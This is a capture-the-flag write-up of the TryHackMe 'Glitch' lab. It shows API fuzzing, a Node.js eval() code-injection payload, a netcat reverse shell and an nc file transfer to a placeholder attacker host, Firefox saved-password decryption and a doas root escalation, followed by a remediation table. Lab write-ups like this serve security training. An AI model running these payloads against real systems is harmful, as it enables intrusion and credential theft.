# TryHackMe — Glitch

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** API parameter fuzzing, Node.js/Express unsafe `eval()` RCE, Firefox profile credential extraction (`firefox_decrypt`), SUID `doas` privilege escalation

> This writeup redacts/masks credential and flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Glitch is an easy-rated room built around a custom Node.js/Express web API with a genuinely dangerous design flaw: one endpoint evaluates query parameters directly as JavaScript via `eval()`. Confirming and weaponizing this via `child_process.exec()` provides a reverse shell. From there, a saved Firefox browser profile is extracted and decrypted offline, recovering a second account's credentials. Privilege escalation to root exploits a SUID-set `doas` binary (a lightweight `sudo` alternative), used directly to spawn a root shell.

## Enumeration

### Nmap

A single web service was found on port 80 (Node.js/Express backend).

### API Discovery

Reviewing the page's client-side JavaScript revealed calls to two API endpoints:

```
/api/access
/api/items
```

`/api/access` returned a Base64-encoded token:

```json
{"token":"dGhpc19pc19ub3RfcmVhbA=="}
```

(decoding to `this_is_not_real` — a deliberate misdirection in the room's design).

`/api/items`, when requested with `GET`, returned a themed JSON dataset (sins, deaths, errors). Testing the same endpoint with a **`POST`** request instead returned a different, more revealing response:

```json
{"message":"there_is_a_glitch_in_the_matrix"}
```

This suggested the endpoint expected additional parameters not present in a bare POST.

### Parameter Fuzzing

```bash
ffuf -X POST -w /usr/share/wordlists/dirb/common.txt -u "http://10.10.62.16/api/items?FUZZ=test" -fs 45 -mc all
```

Comparing response sizes against the baseline (45 bytes, from a plain `curl -X POST`) identified a parameter, **`cmd`**, that produced a distinctly different (and much larger) response — a server-side error (`500`).

## Initial Access

### Discovering the `eval()` Vulnerability

Submitting a test value for `cmd` returned a Node.js stack trace:

```
ReferenceError: test is not defined
    at eval (eval at <anonymous> (/var/web/routes/api.js:25:60), <anonymous>:1:1)
```

This confirmed the application was passing the `cmd` parameter's value **directly into JavaScript's `eval()`** — an extremely dangerous pattern, since `eval()` executes its argument as live code with the same privileges and access as the rest of the application, including Node's built-in modules.

### Exploitation — RCE via `child_process`

Since arbitrary JavaScript could be evaluated, Node's built-in `child_process` module was used to execute OS-level commands:

```
cmd=require("child_process").exec('id')
```

This confirmed command execution. A full reverse shell payload was then submitted the same way (via Burp Suite, to properly handle URL encoding of special characters):

```
POST /api/items?cmd=require("child_process").exec('rm+/tmp/f;mkfifo+/tmp/f;cat+/tmp/f|/bin/sh+-i+2>%261|nc+<attacker-ip>+1337+>/tmp/f') HTTP/1.1
Host: 10.10.62.16
```

With a listener running:

```bash
nc -nlvp 1337
```

This returned a reverse shell as a standard user, and `user.txt` was retrieved.

## Lateral Movement — Firefox Credential Extraction

Browsing `/home`, a `.firefox` directory (a saved browser profile) was found belonging to the compromised account. Firefox profiles store saved logins encrypted at rest, decryptable offline with the correct tooling.

### Transferring the Profile

The profile directory was packaged and streamed directly to the attacker machine over a raw TCP connection:

```bash
# attacker
nc -vlp 1234 | tar xf -
# victim
tar cf - .firefox | nc <attacker-ip> 1234
```

### Decrypting Saved Credentials

```bash
python3 /opt/firefox_decrypt/firefox_decrypt.py .firefox
```

After selecting the relevant profile, this decrypted a saved login:

```
Website:  https://glitch.thm
Username: v0id
Password: [REDACTED]
```

### Switching Users

```bash
su v0id
```

This provided a shell as **`v0id`**.

## Privilege Escalation

Searching for SUID binaries:

```bash
find / -perm -u=s 2>/dev/null
```

revealed an uncommon entry: **`doas`** — a lightweight, OpenBSD-originated alternative to `sudo`, functionally similar in that it allows running commands as another user (commonly root) per its own configuration file.

### Exploitation

```bash
doas -u root /bin/bash
```

Since the binary's SUID bit was set and its configuration permitted this invocation, this spawned a shell running as **root**. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Unsafe `eval()` on user input | The `/api/items` endpoint's `cmd` parameter was passed directly into JavaScript's `eval()`, allowing arbitrary code execution | Never pass user-controlled input to `eval()` (or `Function()`, `vm.runInContext`, etc.); if dynamic evaluation is genuinely required, use a heavily sandboxed, restricted expression parser instead |
| Saved browser credentials readable by the compromised account | A Firefox profile containing saved logins was accessible and decryptable by anyone with filesystem access to the account | Avoid saving sensitive credentials in a browser's password manager on shared or production systems; use a dedicated, properly access-controlled password manager instead |
| Misconfigured/overly permissive `doas` rule with SUID set | The `doas` binary's SUID bit and configuration allowed unrestricted escalation to root | Apply least privilege in `doas.conf` (scope rules to specific commands, not blanket `root` access); avoid setting the SUID bit unnecessarily broadly |

## Tools Used

- `nmap` — port/service scanning
- Browser developer tools — client-side API endpoint discovery
- `ffuf` — API parameter fuzzing
- Burp Suite — RCE payload delivery
- `netcat` — reverse shell listeners and raw file transfer
- `firefox_decrypt` — offline Firefox profile credential decryption
- `doas` (SUID) — final privilege escalation to root
